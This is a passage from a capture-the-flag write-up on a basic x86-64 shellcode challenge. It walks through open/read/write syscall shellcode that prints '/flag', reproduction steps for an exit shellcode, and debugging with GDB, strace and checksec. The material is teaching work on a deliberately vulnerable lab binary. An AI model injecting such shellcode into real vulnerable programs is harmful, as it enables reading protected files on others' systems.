| RSI | 0 | `O_RDONLY` |
| RDX | 0 | Mode argument |

The filename is stored at:

```asm
filename:
    db "/flag", 0
```

The terminating null byte is important because Linux expects a null-terminated filename string for `open`.

The return value is placed in RAX.

On successful opening, RAX contains a file descriptor.

Because the challenge closes descriptors above 2 beforehand, the newly opened descriptor will normally be 3 when the standard descriptors remain available.

However, the payload correctly uses the returned descriptor instead of hardcoding 3.

#### 14.3 Second operation: read

```asm
mov edi, eax
mov rsi, rsp
mov edx, 0x100
xor eax, eax
syscall
```

The Linux x86-64 syscall number is:

```text
0 = read
```

The payload passes:

| Register | Purpose |
|---|---|
| RDI | File descriptor returned by `open` |
| RSI | Destination buffer |
| RDX | Maximum read length |
| RAX | Syscall number 0 |

The destination is the stack pointer:

```asm
mov rsi, rsp
```

Earlier:

```asm
sub rsp, 0x100
```

reserved 256 bytes of stack space.

The payload therefore requests up to 256 bytes.

The `read` return value indicates how many bytes were actually read, or a negative error value.

#### 14.4 Third operation: write

```asm
mov edx, eax
mov edi, 1
mov rsi, rsp
mov eax, 1
syscall
```

The Linux x86-64 syscall number is:

```text
1 = write
```

The arguments are:

| Register | Purpose |
|---|---|
| RDI | File descriptor 1, standard output |
| RSI | Buffer containing data |
| RDX | Number of bytes to write |
| RAX | Syscall number 1 |

The preceding instruction:

```asm
mov edx, eax
```

uses the return value of `read` as the number of bytes to write.

This avoids assuming that the file contains exactly 256 bytes.

#### 14.5 Fourth operation: exit

```asm
mov eax, 60
xor edi, edi
syscall
```

This is the same exit operation already verified by our initial shellcode.

---

#### 14.6 Important reliability issue in the proposed payload

There is an important improvement to make before treating this as a reliable final payload.

The current payload does not check the return values of `open` and `read`.

Linux syscall errors are returned as negative values in RAX.

For example:

- `open` can fail.
- `read` can fail.
- A successful `read` can also return zero at end-of-file.

If `open` fails, the subsequent `read` receives an invalid file descriptor.

If `read` then returns a negative error, the instruction:

```asm
mov edx, eax
```

copies the low 32 bits into EDX. A negative result can therefore become a very large unsigned write length.

A more reliable implementation should check results:

```asm
test rax, rax
js .exit
```

After a syscall, this can detect a negative return value.

After `read`, the program should also handle a zero-length result before attempting to write.

A robust implementation should additionally account for partial writes.

These checks are important because a shellcode payload should not assume that every kernel operation succeeds.

---

### 15. Complete Reproduction Guide

This section reproduces the verified portion of the work from a clean challenge session.

#### Stage 1 — Enter the challenge

```bash
cd /challenge/
```

Inspect:

```bash
ls
```

Expected files:

```text
DESCRIPTION.md
binary-exploitation-basic-shellcode
binary-exploitation-basic-shellcode.c
```

#### Stage 2 — Read the challenge objective

```bash
cat /challenge/DESCRIPTION.md
```

Recorded output:

```text
Write and execute shellcode to read the flag!
```

#### Stage 3 — Inspect the source

```bash
cat /challenge/binary-exploitation-basic-shellcode.c
```

Identify:

- Stack buffer allocation.
- Input reading.
- Disassembly function.
- Execution through a function-pointer cast.

#### Stage 4 — Enter a writable directory

```bash
cd ~
```

#### Stage 5 — Create the assembly file

```bash
cat > exit.asm <<'EOF'
BITS 64
mov rax, 60
mov rdi, 0
syscall
EOF
```

#### Stage 6 — Assemble

```bash
nasm -f bin exit.asm -o exit.bin
```

#### Stage 7 — Inspect machine code

```bash
xxd -g 1 exit.bin
```

Expected recorded output:

```text
00000000: b8 3c 00 00 00 bf 00 00 00 00 0f 05
```

#### Stage 8 — Execute

```bash
/challenge/binary-exploitation-basic-shellcode < exit.bin
```

The expected disassembly, as observed:

```text
0x00007ffd3dbb1af0 | b8 3c 00 00 00 | mov eax, 0x3c
0x00007ffd3dbb1af5 | bf 00 00 00 00 | mov edi, 0
0x00007ffd3dbb1afa | 0f 05          | syscall
```

The runtime address can change.

#### Stage 9 — Verify the exit status

```bash
echo $?
```

Recorded output:

```text
0
```

This completes the verified execution test.

---

### 16. Further Debugging and Exploit-Development Tools

The following tools were not used during the recorded execution test, but they are useful for extending the investigation.

#### 16.1 GDB

GDB allows us to inspect the program while it is running.

Start with:

```bash
gdb -q /challenge/binary-exploitation-basic-shellcode
```

Useful commands:

```gdb
set disassembly-flavor intel
```

Select Intel syntax.

```gdb
set disable-randomization off
```

Keep ASLR enabled when supported by the environment and debugger permissions.

```gdb
break main
```

Set a breakpoint at the beginning of `main`.

```gdb
run < ~/exit.bin
```

Run with our shellcode file supplied through standard input.

### Inspect registers

```gdb
info registers
```

Important individual registers:

```gdb
info registers rip rsp rbp rax rdi rsi rdx
```

### Inspect stack memory

```gdb
x/32gx $rsp
```

### Inspect bytes

```gdb
x/32bx $rsp
```

### Inspect instructions

```gdb
x/12i ADDRESS
```

Replace `ADDRESS` with the actual runtime address discovered in the current execution.

These commands allow us to correlate machine instructions, stack memory, and processor state.

#### 16.2 objdump

Inspect the compiled executable:

```bash
objdump -d -Mintel /challenge/binary-exploitation-basic-shellcode
```

This can reveal the compiled instruction sequence.

Inspect relocation information:

```bash
objdump -R /challenge/binary-exploitation-basic-shellcode
```

#### 16.3 readelf

Inspect the ELF header:

```bash
readelf -h /challenge/binary-exploitation-basic-shellcode
```

Inspect program headers:

```bash
readelf -W -l /challenge/binary-exploitation-basic-shellcode
```

Look for:

```text
GNU_STACK
```

This helps investigate stack permission metadata.

#### 16.4 checksec

Run:

```bash
checksec --file=/challenge/binary-exploitation-basic-shellcode
```

This can report relevant binary security properties such as:

- NX.
- PIE.
- Stack canaries.
- RELRO.

Do not assume the mitigation status before collecting its output.

#### 16.5 strace

System calls can be inspected through:

```bash
strace -f -e trace=read,write,open,openat,exit,exit_group /challenge/binary-exploitation-basic-shellcode < ~/exit.bin
```

This is especially useful when investigating a direct-syscall payload.

For the proposed flag-reading payload, tracing could establish whether the kernel received the expected file operations.

#### 16.6 /proc/PID/maps

During a running or paused process, inspect:

```bash
cat /proc/PID/maps
```

Replace `PID` with the actual process ID.

This provides information about mapped memory regions and their permissions.

For example, permissions such as:

```text
r-xp
```

indicate readable, executable, private mappings.

The actual mapping containing the shellcode buffer would be particularly useful for verifying the runtime execution environment.

---

### 17. Mistakes and Technical Lessons

Our investigation included several mistakes that are worth documenting.

| Mistake | What happened | Technical lesson |
|---|---|---|
| `acd /challenge/` | Command not found | Use valid shell commands |
| Writing in `/challenge` | Permission denied | Generate files in a writable directory |
| Feeding repeated `a` bytes | Invalid instruction | ASCII bytes are not automatically valid shellcode |
| Treating a stack address as fixed | Different addresses appeared | Understand runtime randomization |
| Using `exit(0)` as a flag solution | Process terminated successfully without reading the flag | Execution success and objective completion are different |
| Assuming the entire requested read length is received | `read()` returned only available input bytes | Always use actual syscall return values |

### Important correction about the first failure

The initial `0x61` bytes are invalid in 64-bit mode.

They are not `pop rcx` instructions.

This distinction is important when interpreting hexadecimal dumps.

### Important distinction about the diagnostic output

The first failed execution also showed:

```text
04 00 00 00
```

after the newline at the end of the submitted input.

These bytes should not automatically be interpreted as part of the submitted shellcode.

The source contains this display loop:

```c
for (unsigned int i = 0; i <= shellcode_size; i += 16)
{
    printf("0x%016lx | ", (unsigned long)shellcode_addr+i);

    for (int k = 0; k < 16; k++)
        printf("%02hhx ", ((uint8_t*)shellcode_addr)[i+k]);

    printf("\n");
}
```

This prints 16 bytes per row even when fewer than 16 bytes remain in the final row.

Consequently, the final diagnostic line can display bytes beyond the number received from stdin.

For the observed 60-byte input, the final row began at offset `0x30` and displayed 16 bytes, including four bytes after the submitted input.

The buffer itself was allocated with 4096 bytes, so these four displayed bytes were still within the declared array in this instance. They were simply beyond the input returned by `read()`.

However, if the buffer were completely filled with 4096 bytes, the loop's `<=` condition could cause it to read beyond the allocated array.

This is a diagnostic-printing bug, not evidence that our input overflowed the shellcode buffer.

---

### 18. Advanced Researcher Insights

Several additional investigations would improve our understanding of this challenge.

#### 18.1 Verify stack executable permissions

The successful execution indicates that the challenge runtime allowed execution from the stack buffer.

We should verify the mechanism through:

```bash
readelf -W -l /challenge/binary-exploitation-basic-shellcode
```

And, while the process is paused:

```bash
cat /proc/PID/maps
```

This connects the source-level execution expression to actual memory permissions.

#### 18.2 Inspect the exact control-flow transition

The source contains:

```c
((void(*)())shellcode)();
```

A useful debugger experiment is to stop immediately before this expression.

Then inspect:

```gdb
info registers
```

The next investigation should establish:

- The shellcode pointer.
- The current RSP.
- The current RIP.
- The memory bytes at the shellcode location.
- The permissions of that memory region.

This would provide direct execution-state evidence rather than relying only on printed addresses.

#### 18.3 Compare interactive input with file redirection

Our original test supplied ASCII characters through an interactive terminal.

The successful test used:

```bash
< exit.bin
```

These input methods have a useful practical distinction.

A terminal in canonical mode normally delivers input after a newline, so the newline becomes part of the data returned by `read()`.

Raw file redirection supplies exactly the file's bytes and does not add a newline.

This is why raw binary files are preferable for reproducible shellcode testing.

#### 18.4 Investigate syscall errors

The next-stage flag-reading payload should be tested for:

- Successful file opening.
- Permission failures.
- File-not-found errors.
- Empty files.
- Partial reads.
- Partial writes.

A robust payload checks negative return values rather than assuming every syscall succeeds.

#### 18.5 Compare assembly and compiled output

For further analysis, assemble different instruction variants and compare:

```bash
nasm -f bin
xxd -g 1
```

This helps develop an understanding of how assembly instructions map to opcode sequences.

The relationship between assembly, machine code, and disassembly is fundamental to reverse engineering.

---

### 19. Final Findings

The investigation established the following facts.

| Finding | Evidence | Result |
|---|---|---|
| The challenge reads shellcode from stdin | Source code and runtime output | Confirmed |
| The shellcode buffer is on the stack | Source and printed runtime addresses | Confirmed |
| Buffer allocation is 0x1000 bytes | Source code and runtime output | Confirmed |
| Stack locations vary between executions | Two different printed addresses | Observed |
| Capstone disassembles x86-64 instructions | Source configuration and output | Confirmed |
| Invalid `0x61` input fails in 64-bit mode | Failed disassembly and SIGILL | Confirmed |
| NASM successfully generates raw machine code | `xxd` output | Confirmed |
| The exit shellcode executes successfully | Three-instruction disassembly and process completion | Confirmed |
| Exit status is zero | `echo $?` | Confirmed |
| Flag-reading payload has been executed | No execution evidence supplied | Unverified |
| Flag contents were retrieved | No flag output supplied | Unverified |

#### Final technical conclusion

The most important achievement of this investigation was understanding the complete path from raw input to processor execution.

We started with arbitrary ASCII bytes, observed why they failed as machine instructions, constructed valid x86-64 assembly, generated raw machine code, inspected the resulting hexadecimal bytes, and successfully executed the payload from a randomized stack location.

The investigation also demonstrated why position independence matters and how Linux system calls can be invoked directly through register-based interfaces.

The next logical stage is to verify the proposed file-reading payload, implement appropriate syscall error handling, and capture the actual flag-retrieval execution evidence.

**The key lesson: In exploit development, never stop at constructing a payload. Understand its memory location, instruction encoding, execution state, operating-system interactions, and independently verify the final result.**

---

*Research scope: This write-up distinguishes the verified exit-shellcode experiment from the proposed but unverified flag-reading payload. All runtime addresses and command outputs are retained from the supplied terminal session; additional debugging steps are explicitly presented as recommendations.*
